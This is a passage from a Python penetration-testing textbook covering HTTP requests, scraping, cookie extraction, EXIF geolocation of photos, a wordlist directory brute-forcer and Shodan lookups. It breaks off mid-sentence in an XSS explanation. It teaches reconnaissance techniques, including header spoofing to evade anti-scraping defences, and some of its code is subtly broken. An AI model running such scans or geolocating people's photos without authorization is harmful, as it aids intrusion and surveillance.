By the end of this chapter, you will understand different HTTP methods and will create Python scripts using the HTTP methods like GET, POST, PUT, and so on. The chapter will discuss Python modules (Beautiful Soup and Requests) and how to create a script using them to parse URLs from different web applications.

The chapter will teach how to create scripts to extract cookies and live sessions from web applications. You will learn how to use Python to extract images and documents from web applications and how to use Python modules to extract image metadata like date and time, camera module, and geolocation. The chapter will include a section on how to use Python to scan the web application for hidden web directories using dictionary files, along with how to use the Scrapy module to parse URLs from dynamic web application pages.

[HTTP methods with Python](#contents.xhtml_sc2_222a)

Web applications work either in HTTP or HTTPS protocol. Communication occurs between clients/users through requests and responses. So when a user sends a request to the website, it takes the request and forwards it to the web server or backend, and then we receive the response that holds what we requested.

Web application requests have many types, those types are called HTTP methods, like GET, which requests data, or POST, which is used to send data like credentials on the login page, and there are many other methods, such as the following:

| HTTP methods |
| --- |
| GET | GET request means to retrieve information/data. |
| POST | POST request means to send data to the webserver: Information, credentials, and uploading. |
| HEAD | Same as GET, but only submits the status line and header section. |
| TRACE | It is for a message loop-back to test along the path to the target resource. |
| PUT | It replaces all the current representations of the web resource with the uploaded content. |
| DELETE | It removes the current representations of the web resource given by URI. |
| CONNECT | This method establishes a tunnel to the web server that is identified by the target resource. |
| OPTIONS | It explains the communication options for the target. |
| PATCH | This method is used to apply partial modifications to a target resource. |

Table 8.1: HTTP methods

Now, let us get practical and use different HTTP methods with Python 3\. For example, let us create a simple GET method request. Refer to [Figure 8.1](#ch08.xhtml_fig8-1).

Note: For the purpose of testing our scripts, you need to install a web server on your virtual machine like XAMPP from [https://www.apachefriends.org/download.html](https://www.apachefriends.org/download.html) or you can install Apache on Linux from that command sudo apt install apache2:

1.  import  urllib.request
2.  import  urllib.parse

4.  link = ‹http://192.168.0.102/xampp/’
5.  get = urllib.request.urlopen(link)
6.  print(get.read().decode('utf-8'))

As we see in the above code, we have imported the urllib module which is a standard Python library that uses http.client. This implements the client-side of the HTTPS and HTTP protocol. Also, urllib.request allows us to open, create, or fetch the URL objects before making any requests.

We imported urrlib.parse, which is a module that has been used for matching RFC on URL locators, and it supports many URL schemes like file, http, https, imap, sip, telnet, and many others.

In the script above, we have mentioned the target URL, which is the XAMPP we installed in our operating system, and sent the URL to the stdin of a CGI to read the data, which is returned to us. When we execute our script, it will give us the following results:

![](images/Figure_8.1.png)

Figure 8.1: Python GET request - results

As we can see in [Figure 8.1](#ch08.xhtml_fig8-1), when you execute the script with the GET request, it returns the response to us in the terminal. Now we will create a script that will send a POST request to the web server. For the test, you need to install Damn Vulnerable Web App (DVWA), which is a PHP/MySQL web application designed for testing your skills in hacking web applications. You can download DVWA from [http://www.dvwa.co.uk/](http://www.dvwa.co.uk/) and then perform the following steps:

1.  After you download DVWA, extract the compressed file on htdocs in that path C:\xampp\htdocs\DVWA.
2.  You need to apply some configurations. For that you need to open the folder (config) and change the file name inside from config.inc.php.dist to config.inc.php.
3.  You need to edit the config.inc.php file and remove the P@ssw0rd from $_DVWA[ 'db_password' ] and change it to blank. Also, you need to change from the username dvwa fro $_DVWA[ 'db_user' ] and make it root.
4.  You need to change allow_url_fopen and allow_url_include in php.ini file from On to Off. Finally, restart DVWA and create the database. Login with the default username and password (admin – password).

Now, let us create a POST request that will submit our login credentials to DVWA. But before we do that, we need to know what the POST request will look like. We need to intercept the requests using Burp Suite:

![](images/Figure_8.2.png)

Figure 8.2: Python POST request

As we can see in [Figure 8.2](#ch08.xhtml_fig8-2), we intercepted the post. We can see the request has the credentials and crsf token. So, we need to create a script that can submit the post request:

1.  import requests
2.  from bs4 import  BeautifulSoup

4.  site = "http://192.168.0.102/dvwa/login.php"

6.  def  get_token(source):
7.  soup = BeautifulSoup(source, "html.parser")
8.  return  soup.find('input', { "type" : "hidden"})['value']

10.  with  requests.Session()as s:
11.  source = s.get(site).text
12.  login = {
13.  "username" : "admin"
14.  "password" : "password"
15.  "Login" : "Submit"
16.  "user_token" : get_token(source)
17.  }
18.  r = s.post(site, data = login)
19.  print (r.text)

As we can see in the code above, we imported the requests module, the standard library in Python. This module allows us to make HTTP requests and has other features like passing parameters in URLs, sending custom headers, and SSL verification. We also imported the BeautifulSoup module, a library that pulls data out of HTML and XML files and scraps information from web pages.

In line 4, we have mentioned the destination URL. From line 5 to line 8, we have created a function called get_token which will extract the anti-csrf token and return it to us. In line 10, we submit the login credentials along with the anti-csrf token that we have extracted. When we execute the script, it will give us the following results:

![](images/Figure_8.3.png)

Figure 8.3: Python POST request - results

We can apply other HTTP methods with the request module. In the following script, we are going to apply the put method:

1.  import requests

3.  #Making a PUT request
4.  method = requests.put('http://192.168.0.102/mutillidae/')

6.  print(method)

8.  print(method.content)

In the above code, we have applied the put method by importing the requests simple API, which means all forms of the HTTP methods, and we print the response code if it returns 200:

![](images/Figure_8.4.png)

Figure 8.4: Python put request results

We can change the requests API to another method, like the following:

>>> method = requests.put('http://192.168.0.102', data = {'key':'value'})

>>> method = requests.delete('http://192.168.0.102')

>>> method = requests.head('http://192.168.0.102')

>>> method = requests.options('http://192.168.0.102')

[Python modules](#contents.xhtml_sc2_223a)

As we have mentioned before, the BeautifulSoup module is being used to pull data out of the HTML and XML files and scrap information from the web pages. Also, BeautifulSoup is useful when it comes to data analysis and machine learning projects, which handle scraping websites to gather information. It is also useful for penetration testers when they conduct web application assessments. Beautiful Soup 4 is compatible with Python 2.7 and Python 3\. You can install beautifulsoup4 by typing this command in your terminal $ pip3 install beautifulsoup4 requests.

The requests library simply is the standard of making HTTP requests in simple API, like basic and digest authentication – cookies and redirections passing parameters in URLs and sending custom headers, SSL Verification, and many more.

Web scraping is useful when it comes to automating the actions the user does while browsing. These are useful for data research for penetration testers. Researchers also use this for SEO monitoring, which collects data from clients’ websites and many other areas.

[Parsing URLs](#contents.xhtml_sc2_224a)

The first thing we do when we start penetration testing of a web application is to collect hyperlinks inside the web pages, to understand the different functionalities of the web applications and if the website connects to other subdomains. We will now create a different script that will collect information from websites:

2.  from bs4 import  BeautifulSoup
3.  import requests

5.  target = input("Enter Target URL: ")
6.  page = requests.get(target)
7.  info = page.text

9.  soup = BeautifulSoup(info, 'lxml')
10.  tags = soup.find_all('a')
11.  for tag in tags:

13.  print(tag.get('href'))

In the code above, we have imported the BeautifulSoup and requests modules. In line 5, is the target web page we need to extract the URLs from it. In line 6, we check if we can access the web page by sending the get request. In line 7, we take the page source code into a variable.

In line 9, we are parsing the text by using BeautifulSoup to make the data structure out of the web page so it will be easier to navigate the HTML tags. In line 10, we extracted the <a> tags into a list. From line 13 to 14, we used the for loop to extract specific tags which are links that have the attribute href. When we execute the script, we will have the following results:

![](images/Figure_8.5.png)

Figure 8.5: BeautifulSoup parsing URL’s - result

As we can see in [Figure 8.5](#ch08.xhtml_fig8-5), we got the URLs inside the web page.

In the previous script, we used the soup.find_all() method to extract the href that can be found inside the web page. There is another method, which is soup.find(). It only finds the first HTML element, also soup.find() support finding elements using (id). For example: soup.find("a", id="url1").

Not all the elements have (id), therefore we can use the DOM elements with any attribute. For example: soup.find_all(attrs={"data-args": "dir"}).

Also, we have used (a) html tag, which is the most common tag along with (p) which represents a paragraph. However, other tags can be used like the following:

| <div> | This indicates a division, or area, of the page. |
| <b> | This bolds any text inside. |
| <img> | This embeds an image into the document. |
| <i> | This italicizes any text inside. |
| <form> | This creates an input form. |

Table 8.2: Some HTML tags

There are many other HTML tags. You can read them here: [https://developer.mozilla.org/en-US/docs/Web/HTML/Element](https://developer.mozilla.org/en-US/docs/Web/HTML/Element).

Many websites have set defenses to prevent scrapers from reaching their data. So, we can create a script that bypasses that precaution by spoofing a header so it will look like a browser:

1.  import requests
2.  from bs4 import  BeautifulSoup

5.  headers = {
6.  'Access-Control-Allow-Origin': '*',
7.  'Access-Control-Allow-Methods': 'GET',
8.  'Access-Control-Allow-Headers': 'Content-Type',
9.  'Access-Control-Max-Age': '2600',
10.  'User-Agent': 'Mozilla/5.0 (X11; Windows NT 6.1; Win64; x64; rv:47.0) Gecko/20100101 Firefox/52.0'
11.  }
12.  ...
13.  target = input("Enter Target URL: ")
14.  reques = requests.get(target, headers)
15.  soup = BeautifulSoup(reques.content, 'html.parser')
16.  print(soup.prettify())

As we can see in the above code, we have imported the requests and BeautifulSoup modules and from line 5 to line 11, we have created a header. So, it will look like a browser that requests parsing URLs. In line 13, we have put the target website or web page. In line 14, we have created an object that accepts raw content from the response, and the second parameter (HTML) is mentioned to BeautifulSoup, which is an HTML document. When we execute our script, it will give us the following results:

![](images/Figure_8.6.png)

Figure 8.6: BeautifulSoup parsing URL’s - result

As we can see in [Figure 8.6](#ch08.xhtml_fig8-6), the script has shown us all the links and herf’s on the web page.

[Extracting cookies](#contents.xhtml_sc2_225a)

Web application cookies or sessions are important as they are one of the steps to understanding how the application handles session management and what kind of web application firewall (WAF) the web application is using. We can identify many WAFs from web sessions like F5, WebKnight, and web security.

Also, there are many web application vulnerabilities related to session management, for instance, session fixation which is a type of attack that allows the attacker to hijack a valid user session. This type of attack finds the limitation of the way the web application manages the session ID. When the user authenticates themselves, it does not assign a new session ID, which makes the attacker use the existing session ID and take over the account.

Also, another attack related to the session control mechanism handled by a session token is session hijacking. We all know that HTTP communication uses many different TCP connections, so the web server uses a token that identifies every user connection. This token is sent by the web server after the client browser conducts a successful client authentication. The token could be used in many different ways like URL, headers, and HTTP as a cookie. Session hijacking is when the attacker can compromise the session token or predict a valid session token to have unauthorized access to the web server.

As we can see, using Python to identify how the session looks is the first step if we want to test the vulnerabilities. So, let us create a simple script that extracts the session’s cookie:

1.  import requests

3.  session = requests.Session()
4.  print(session.cookies.get_dict())
5.  {}
6.  response = session.get('http://192.168.0.121/mutillidae/’)
7.  print(session.cookies.get_dict())

In the above code, we have imported the requests module. In line 3, we create a Session object in the session variable, which allows us to persist certain parameters across requests. It persists cookies across all the requests for the current sessions. From lines 4 to 7, we observe the cookies before and after a request:

![](images/Figure_8.7.png)

Figure 8.7: Requests parsing cookies - results

As we can see in [Figure 8.7](#ch08.xhtml_fig8-7), we have run our script against DVWA, Mutillidae, and its grab session cookies:

1.  import requests

3.  url = input("Enter Target Site: ")

5.  response = requests.get(url)

7.  response.cookies

9.  for cookie in  response.cookies:
10.  print('cookie domain = ' + cookie.domain)
11.  print('cookie name =' + cookie.name)
12.  print('cookie value =' + cookie.value)
13.  print('====================================')

In the above code, we imported the requests module. In line 3, we the target URL from the user. In line 5, we sent a get request to the target site. From lines 7 to 13, we got the HTTP response cookies and then used a for loop to print each cookie value:

![](images/Figure_8.8.png)

Figure 8.8: Requests parsing ALL cookies - results

As we can see in [Figure 8.8](#ch08.xhtml_fig8-8), we have printed the cookie values of Facebook such as cookie domain, cookie name, and cookie value.

[Extracting images and documents](#contents.xhtml_sc2_226a)

Web applications expose sensitive information, when they are misconfigured. That information is placed in many areas on the website, and that information has many forums like images and documents like Word, XLS, and PDF files. This may expose technical or financial information. Information can be in the directories and page’s source code.

Attackers could use this information to leak sensitive data online and harm the company’s reputation or make him/her understand the system type. Python can help us to find the type of information that will be efficient and time-saving.

One of the main OSINT for red teamers, government agencies, digital forensics experts, and data analysis companies is image metadata. It is the information that can be found in images, like camera type, date, and location information.

Some online tools and services can expose metadata from images like http://fotoforensics.com/, in which you can upload your own images or post the image link. But first, we need to extract all the images from the website before we extract the metadata from it. So, let us create a Python script that can extract images from the webpage:

1.  from  urllib.request  import  urlopen
2.  from bs4 import  BeautifulSoup
3.  import re

5.  target = input ('Enter Target WebSite: ')
6.  page = urlopen(target)
7.  bs = BeautifulSoup(page, 'html.parser')
8.  photos = bs.find_all('img', {'src':re.compile('.jpg')})
9.  for photo in photos:
10.  print(photo['src']+'\n')

13.  num1 = input("Enter image Link: ")
14.  num2 = input("Enter image name: ")
15.  urllib.request.urlretrieve(num1, num2)

As we can see in the code above, we have imported the urllib.request module and imported BeautifulSoup. We have also imported (re), which is a module that provides regular expression matching operations. In line 5, we take the target website as input from the user. In line 6, we used the urlopen method to fetch the website.

In line 7, we used BeautifulSoup to pull the data out from HTML. From line 8 to line 10, we used the find_all() method to pull images from the page and print them. From line 13 to line 15, we can select any image file and download it using the urllib.request.urlretrieve method. When we execute our script, we will get the following results:

![](images/Figure_8.9.png)

Figure 8.9: Parsing all images - results

As we can see in [Figure 8.9](#ch08.xhtml_fig8-9), we have targeted a website page that has some information and images for home decorations. We also received the image links that exist on the target web page. Then we selected an image link to download.

[Images metadata](#contents.xhtml_sc2_227a)

After we get the images from the previous script in [Figure 8.17](#ch08.xhtml_fig8-17), we can do forensics on those images, like extracting metadata information such as device model, time, and date of image creation, which are useful for forensic investigation.

One of the Python libraries that supports image opening, manipulating, and saving different file formats is the PIL module, also known as Pillow. We also have the Image class which loads images from files and creates new ones. For example:

from PIL import Image

ph = Image.open("301QjC.jpg")

ph.rotate(45).show()

This code opens our image from the hard disk, rotates it to 45 degrees, and opens in an external viewer. There are many other functions like image sizing, processing, merging, and so on. So, we will use the PIL module to extract the image metadata:

1.  import  os,sys
2.  from  PIL import Image
3.  from  PIL.ExifTags import TAGS

6.  photo = "DSCN0010.jpg"
7.  info = Image.open(photo)

9.  exif = {}

11.  for  tag, value in info.getexif().items():
12.  if  tag in TAGS:
13.  exif[TAGS[tag]] = value

15.  print  (exif)

As we can see in the code above, we have imported the PIL module or Pillow and Image class. We also imported the TAGS module to be able to read the EXIF tag name strings, and we imported the os module to read files from the hard disk. In line 6, we have imported the photo; in line 7, we read the photo using the open() function.

From line 9 to line 15, we used the getexif() method to make image metadata humanly readable and items() to return the results in a dictionary. When we extracted the script, we got the following results:

![](images/Figure_8.10.png)

Figure 8.10: Image metadata – extract geolocation

As we can see in [Figure 8.10](#ch08.xhtml_fig8-10), we have the metadata of the image like data and time, camera type, and so on.

Also, images expose the geolocation in their metadata which can be very useful for forensics investigation. So, let us create a script that can expose the image location:

1.  import exifread

3.  photo=exifread.process_file(open('001.jpg','rb'))
4.  time=photo['Image DateTime']
5.  print(time)

7.  latitude=photo['GPS GPSLatitude']
8.  print(latitude)

10.  longitude=photo['GPS GPSLongitude']
11.  print(longitude)

In the code above, we have imported exifread, which the Python library uses to extract the image’s metadata. In line 2, we open the JPG image we have downloaded using exifread.process_file. From line 4 to line 11, we have used the exifread tags like time, latitude, and longitude to extract the GPS coordinates. When we execute the image, we get the following results:

![](images/Figure_8.11.png)

Figure 8.11: Image metadata – Extract geolocation - results

As we can see in [Figure 8.11](#ch08.xhtml_fig8-11), we have the image time, which is 01/11/2008, and we have the GPS coordinates, that is, latitude and longitude. Let us see where this location is:

![](images/Figure_8.12.png)

Figure 8.12: Geolocation – GPS coordinates

As we can see in [Figure 8.12](#ch08.xhtml_fig8-12), we have opened [https://www.gps-coordinates.net/driving-directions](https://www.gps-coordinates.net/driving-directions) and have entered the latitude and longitude and location being identified in Address: Antica strada vicinale della Pia, 58046 Gavorrano GR, Italy.

[Hidden web directories](#contents.xhtml_sc2_228a)

Finding a hidden web directory is one of the initial methods the penetration tester will apply when they start the web application assessment. That is because finding hidden web directories can lead him to sensitive files and folders, such as directory listing issues.

Also, directory listing on a web server may lead attackers to compromise the webserver in many cases if that directory holds configuration files of the webserver. Directory listing occurs due to the misconfiguration or default configuration of the web server.

One of the famous tools that find the hidden directories are Dirb or Dirbuster which exits on Kali Linux. It brute forces a web server based on wordlists:

![](images/Figure_8.13.png)

Figure 8.13: DIRB

As we can see in [Figure 8.13](#ch08.xhtml_fig8-13), Dirb is scanning the DVWA to find any hidden directories using wordlists and it returns the response 200 or 403, 404, and so on. Let us create a Python script that can find any hidden directories using wordlists:

1.  #!/usr/bin/python3

3.  import requests
4.  from  fake_useragent  import UserAgent

6.  def  web_scanner():
7.  ua = UserAgent()
8.  user_agent = ua.random
9.  web = 'http://192.168.166.128/DVWA/'
10.  fileoc = 'wordlist.txt'
11.  with open(fileoc) as  fp:
12.  for line in  fp:
13.  line = line.strip()
14.  combined = web + line
15.  r = requests.get(combined, headers={'User-Agent': user_agent})
16.  if  r.status_code == 200:
17.  print(line, '\n', r, " BINGO")
18.  elif  r.status_code == 404:
19.  print(line, '\n', r, " Not Found")

21.  web_scanner()

As we can see in the code above, we have imported requests: A popular Python library used for making HTTP requests. It simplifies the process of interacting with web servers compared to the built-in urllib library.

fake_useragent: This library is used to generate a random user-agent header for each request. Websites and web applications use the user-agent string to identify the browser and operating system of the user. Changing the user-agent can help bypass simple forms of request filtering.

We wrote function: web_scanner. This is the main function of the script. It does not take any parameters. Initializes the UserAgent object and selects a random user-agent string for the session. This randomization helps simulate requests from different browsers and operating systems. web: The base URL of the web application you are testing. In this case, it is set to the address of a DVWA instance. fileoc: The path to a text file (wordlist.txt) that contains a list of paths to append to the base URL for testing. Each line in this file represents a different potential page or directory.

In line 11 the with statement and file handling: Opens wordlist.txt and iterates over each line in the file. Each line is stripped of leading and trailing whitespace (including newline characters) to ensure the URL constructed is valid. Constructs a full URL by appending the stripped line (path) to the base URL. Makes an HTTP GET request to the constructed URL with a randomly selected user-agent header. The response is stored in the variable r. The script checks the HTTP status code of the response. 200: Indicates that the page exists (the request was successful). The script prints the path and BINGO to indicate success. 404: Indicates that the page does not exist (Not Found). The script prints the path and Not Found to indicate failure. Finally, after defining the web_scanner function, it is called at the bottom of the script: This starts the scanning process using the specified URL and wordlist file. When we execute the script, it will give us the following result:

![](images/Figure_8.14.png)

Figure 8.14: Script – Web directory scanner - Results

As we can see in [Figure 8.14](#ch08.xhtml_fig8-14), we got different responses based on the wordlist we used. Some were found 200, and others returned not found.

[Scrapy module](#contents.xhtml_sc2_229a)

Scrapy is a popular Python module that applies an effective way to extract information from websites that can be used for analysis. Scrapy is a framework for crawling websites, processing the data in any way we want, and storing them in any preferred format or structure. The difference between Beautiful Soup and Scrapy is that Beautiful Soup is used on small scales like static HTML pages, but when it comes to web crawling, Scrapy can create spiders on a large-scale scraper.

We can install Scrapy through the command: sudo pip3 install scrapy since scrapy is a framework. Let us start a new project by using the command scrapy startproject new:

![](images/Image220511.png)

Figure 8.15: Scrapy – new project

As we can see in [Figure 8.15](#ch08.xhtml_fig8-15), our new project contains the following elements:

![](images/Figure_8.16.png)

Figure 8.16: Scrapy – project elements

As we can see in [Figure 8.16](#ch08.xhtml_fig8-16), our project consists of many elements, but the most important element is the spider in which all spiders are stored. Now let us create our first spider by typing the following command: Scrapy genspider hacker [www.hackerone.com](http://www.hackerone.com):

![](images/Figure_8.17.png)

Figure 8.17: Scrapy – project elements

As we can see in [Figure 8.17](#ch08.xhtml_fig8-17), our spider has been generated and saved in the spider folder as a new .py file. We can run our spider through the terminal by scrapy crawl hacker. We can run our spider by using the crawl command directly or the runspider command but requires the mentioned spider file location:

1.  import scrapy

3.  class  webspider(scrapy.Spider):
4.  name = 'Hacker'
5.  start_urls = ['https://www.hackerone.com/']

7.  def  parse(self, response):
8.  pass

We have imported the scrapy module and created a new class. The class we created has the following elements: the name variable which identifies the crawler. The start_urls variable has the URL that the crawler will start from. The parse method is used to process the page to extract the necessary content. When we extract the script, the result will look like the following:

![](images/Figure_8.18.png)

Figure 8.18: Scrapy – spider - results

As we can see in [Figure 8.18](#ch08.xhtml_fig8-18), we have the output. However, it is a good idea to get familiar with the target website structure by looking at its HTML source so you can filter the data output.

Scrapy has the option to export the data items in many different file formats like CSV, JSON, XML, and pickle. We can save our data through this command scrapy crawl hacker -o hacker.csv.

[Conclusion](#contents.xhtml_sc2_230a)

In this chapter, we started by learning about different HTTP methods and how to create scripts using the requests module to submit the HTTP methods to web applications. Then we moved to learn about the BeautifulSoup module and how to use it to parse URLs from web applications.

We also learned and practiced how to use Python to extract cookies and sessions from the web applications and how to extract images and documents from the web applications that are useful for hackers in the reconnaissance phase.

We also learned how to use Python to extract image’s metadata information and extract geolocation from them. We also learned about how to scan the hidden web directories using a dictionary list and finally learned how to parse the URLs from the dynamic web pages using the Scrapy module.

In the next chapter, we move to the exploitation phase, and we will learn how to use Python 3 to identify the different vulnerabilities in web applications like XSS, SQL, and so on.

[General questions](#contents.xhtml_sc2_231a)

1.  PATCH: It explains the communication options for the target. True/false
2.  <b> It italicizes any text inside. True/false

[Programming questions](#contents.xhtml_sc2_232a)

1.  urllib.request allows us to open, create or fetch the URL objects. True/false
2.  The BeautifulSoup module is a library that pulls data out of the HTML and XML files. True/false
3.  The soup.find() method extracts the href that can be found inside the web page. True/false
4.  (re) is a module that provides a regular expression of matching operations. True/false
5.  The TAGS module can read the EXIF tag name strings. True/false
6.  The (fake_useragent) module creates a fake user agent as some websites resist the anti-crawl mechanism. True/false
7.  The Scrapy module is effective in extracting information from websites. True/false

[Answers](#contents.xhtml_sc3_233a)

General questions:

1.  False
2.  False

Programming questions:

1.  True
2.  True
3.  False
4.  True
5.  True
6.  True
7.  True

[Programming challenge](#contents.xhtml_sc2_234a)

A data analyst wants to extract the prices of a certain product on Amazon for his research. Use the Scrapy module to extract only the prices on any Amazon product using different methods.

[Further readings](#contents.xhtml_sc2_235a)

*   Scrapy documentation: [https://docs.scrapy.org/en/latest/](https://docs.scrapy.org/en/latest/)
*   Beautiful Soup documentation: [https://www.crummy.com/software/BeautifulSoup/bs4/doc/](https://www.crummy.com/software/BeautifulSoup/bs4/doc/)
*   Requests documentation: [https://requests.readthedocs.io/en/master/](https://requests.readthedocs.io/en/master/)

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 9Attacking Web Applications with Python](#contents.xhtml_ch09a)

[Introduction](#contents.xhtml_sc2_236a)

In the previous chapter, we learned how to gather different information from web applications, which are very useful and required in the smart OSNIT and reconnaissance phase.

In this chapter, we will continue learning how to gather information from Shodan, moving to web application exploitation, starting with cross-site trace, moving to cross-site scripting, and open redirect using Python 3, and we will also learn how to identify and bypass web application firewalls by creating a script that can encode the payloads. Finally, how to exploit the web logic vulnerabilities.

[Structure](#contents.xhtml_sc2_237a)

In this chapter, the following topics will be covered:

*   Information gathering with Shodan
*   Cross-site trace
*   Identifying web application firewalls
*   Cross-site scripting
*   Open redirect with Python
*   Bypassing web application firewalls
*   Encoding your payload
*   Business logic vulnerabilities

[Objectives](#contents.xhtml_sc2_238a)

By the end of this chapter, readers will have gained a comprehensive understanding of a variety of cybersecurity topics and methodologies. Initially, the focus will be on Shodan, a powerful search engine used for security research, detailing how it operates and the methods for extracting critical data such as domains, IP addresses, and banners. Following this, the chapter delves into cross-site trace (XST) attacks, offering guidance on scripting to detect such vulnerabilities within web applications. The narrative then shifts to the identification of web application firewalls (WAFs), discussing the use of different tools and scripting techniques for detection purposes. The chapter also covers the intricacies of cross-site scripting (XSS), including its various forms and scripting strategies to validate false positives. Additionally, it explores the open redirect vulnerability, showcasing how to uncover such flaws through Python programming. A section on bypassing firewalls introduces methods for payload encoding using diverse encoding techniques, enhancing the reader’s ability to navigate security measures. Lastly, the discussion on web logic vulnerabilities provides insights into their identification and exploitation, equipping readers with the necessary knowledge to address these security challenges effectively.

[Information gathering with Shodan](#contents.xhtml_sc2_239a)

When a penetration tester starts an assessment for a company, the first thing he does is find sub-domains and the devices connected to the internet. One of the popular search engines that penetration testers and attackers use is Shodan.

Shodan scans the Internet by looking at IP addresses and ports, collecting banners and metadata from exposed services. This can include HTTP headers from web servers, which might reveal server software versions, cookies, and sometimes even vulnerabilities or misconfigurations. However, Shodan’s primary purpose is not to perform an in-depth analysis of web application logic or vulnerabilities beyond what is exposed through service banners and metadata. Shodan can help identify servers running specific web server software, find web servers with certain headers or response bodies, or locate servers running outdated software potentially vulnerable to exploits as illustrated in the figure below:

![](images/Figure_9.1.png)

Figure 9.1: Shodan search engine

Shodan works by an algorithm that can generate a random IPv4 address, collect a real-time list of connected devices online, query a supported port, and grab a service banner. So let us see a Python script that can use the Shodan API key and search for the domain of our choice:

![](images/Figure_9.2.png)

Figure 9.2: Python use Shodan search engine API

First, we have imported the Shodan module that we can install from the following link: [https://pypi.org/project/shodan/](https://pypi.org/project/shodan/). We created a function named sho. In line 5, we have put the Shodan API key and the keywords that we want to search for. You can find the API key once you log in to your account through this link [https://account.shodan.io/](https://account.shodan.io/).

From line 8 to line 11, we have mentioned the Shodan.search method on the API object that results in the form of a dictionary. From line 12 to line 15, we used the for loop to print the numbers of results that we wanted and found through matches and print the banner and the IP. When we execute the script, it will give us the following results:

![](images/Figure_9.3.png)

Figure 9.3: Python use Shodan Search Engine API: Results

As we can see in [Figure 9.3](#ch09.xhtml_fig9-3), we have used NASA as a keyword to search for and it returned the banners and IPs that have been found.

As we can see in [Figure 9.3](#ch09.xhtml_fig9-3), we got many IPs, but what if we are interested to know more information on the specific IP? You can use Shodan to get more information on a specific target:

![](images/Figure_9.4.png)

Figure 9.4: Shodan enumerate a target

As we can see in [Figure 9.4](#ch09.xhtml_fig9-4), we have imported the Shodan module and created a new function host. We imported the Shodan API. In line 7, we have mentioned our target IP address and used Shodan.host to query about the IP. From line 8 till line 21, we simply print the kind of information we want to know:

![](images/Figure_9.5.png)

Figure 9.5: Shodan enumerate a target: Results

As we can see in [Figure 9.5](#ch09.xhtml_fig9-5), when we execute our script, it gives us the operating system and the organization name if it is available, as shown in the following figure:

![](images/Figure_9.6.png)

Figure 9.6: Shodan complete code

In [Figure 9.7](#ch09.xhtml_fig9-7), we have put two functions together with a nice interface, that can choose between them instead of using two scripts:

![](images/Figure_9.7.png)

Figure 9.7: Shodan complete code

[Cross-site trace](#contents.xhtml_sc2_240a)

Cross-site trace (XST) attack is involved in the use of the cross-site scripting (XSS) and Trace HTTP method. As we have read before, if the TRACE method is enabled, the web server will respond to the request that is being sent using the TRACE method by echoing the response to the same request that was received.

XST is risky as it leads to sensitive information disclosure such as authentication header, or we can use the TRACE method to bypass the HttpOnly cookie flag on cookies. However, in most modern web browsers, it is no longer possible as the XML HTTP request will not send a trace request.

XST is useful when the web application is vulnerable to XSS as the authentication cookie is sent in the HTTP TRACE requests even if the HttpOnly flag is there. So, let us create a Python script that checks if the TRACE method is enabled on a target web server, as shown in the following figure:

![](images/Figure_9.8.png)

Figure 9.8: Python trace method

As we can see in [Figure 9.8](#ch09.xhtml_fig9-8), we imported urllib.request and urllib.error which defines the exception classes for the exceptions that are raised by urllib.request. We have created a function called trace. From line 7 to line 9, we have selected the target website.

In line 10, we used the urllib.request method with the target website and specify the method, which is the TRACE method and the custom headers. In line 11, we used urlopen to fetch data. From line 12 to line 16, we used the if condition to print the status and reason if it is enabled. Otherwise, it will print not vulnerable, as shown:

![](images/Figure_9.9.png)

Figure 9.9: Python trace method: Results

As we can see in [Figure 9.9](#ch09.xhtml_fig9-9), we executed the script on the vulnerable web server in which the TRACE method is enabled and again we executed the script on the webserver not vulnerable.

[Identifying web application firewalls](#contents.xhtml_sc2_241a)

Web application firewalls (WAF) is a shield that helps to protect the web applications by monitoring and filtering HTTP traffic between the web application and the internet. Usually, WAF protects web applications from web attacks like file inclusion, SQL injection, XSS, and other attacks. WAF is a protocol layer 7 in the OSI model. WAF does not help to protect from all types of attacks as WAFs are a part of many other defenses that the organization must apply.

WAFs use many rules to distinguish between malicious requests and normal requests. In other cases, they use the learning mode to add new rules automatically by learning the user behavior. WAFs are operated by three operation modes: Positive model or whitelist-based, negative model or blacklist-based, hybrid model, or a mix between the blacklist and whitelist model. There was an updated WAF’s detection algorithm that been made by ZSL. We can find them in the following articles [https://www.zeroscience.mk/files/wafreport2013.pdf](https://www.zeroscience.mk/files/wafreport2013.pdf) and [https://www.zeroscience.mk/files/wafreport2013v2.pdf](https://www.zeroscience.mk/files/wafreport2013v2.pdf).

Identification of WAFs comes in many ways. Other WAFs change the original response as some web application firewalls add their cookies to the HTTP communication.

To confuse the attacker, other WAFs identify themselves inside the response, and some WAFs respond with specific response codes.

For testing the coming scripts against WAFs, we can install the ModSecurity firewall on our Apache server that is installed in the Kali Linux by typing the following command:

apt-get install libapache2-mod-security2

The second step is to configure ModSecurity as its engine needs rules to work, those rules decide how the communication is to be handled on the webserver. We can do this by running the command: sudo nano /etc/modsecurity/modsecurity.conf.

Change the value of SecRuleEngine from DetectionOnly to On.

After installation we can verify the ModSecuirty version by typing this command: apt-cache show libapache2-mod-security2:

![](images/Figure_9.10.png)

Figure 9.10: ModSecurity verification

We can also verify ModSecurity on our Apache by running the WafW00f tool that identifies the web application firewalls by typing the following command. Refer to [Figure 9.11](#ch09.xhtml_fig9-11):

wafw00f [http://192.168.1.45](http://192.168.1.45)

![](images/Figure_9.11.png)

Figure 9.11: ModSecurity verification

As we can see in [Figure 9.11](#ch09.xhtml_fig9-11), we have scanned the Apache server and wafw00f identified that our server is behind WAF, based on receiving different responses that are (200) and (403).

[Cross-site scripting](#contents.xhtml_sc2_242a)

There are two types of attacks, client-side attack and server-side attack. XSS is a client-side code injection attack. XSS is simply an attack that allows the attacker to execute malicious scripts, usually JavaScript in a web browser of the target user by including the malicious script in a legitimate web page or application.

The attack happens when the target user visits the web page or application that executes the malicious code. We can say the web application is a host that executes the malicious code to the target user’s browser as the user thinks that the script comes from a trusted source. XSS is used at forums and web pages that allow comments, message boards, or URL parameters.

The malicious script can gain access to cookies, session tokens, and much other sensitive information that uses the vulnerable web application and makes the attacker gain access to the account of the user or become web application admin if he/she targets the admin user of the web site. The scripts can also rewrite the content of the HTML page.

XSS occurs when the web application does not validate the user input, and it occurs when data enters the web application through an untrusted web request or data includes dynamic content being sent to the user without proper validation. Refer to the following figure for the working:

![](images/Figure_9.12.png)

Figure 9.12: Reflected/stored cross-site scripting: Explanation

There are three types of cross-site scripting:

*   Reflected XSS: It is the easiest type of cross-site scripting as it occurs when the application receives data in an HTTP request which holds the data that includes the response in a safe way, or in other words, the malicious payload comes from the current HTTP request. For example:

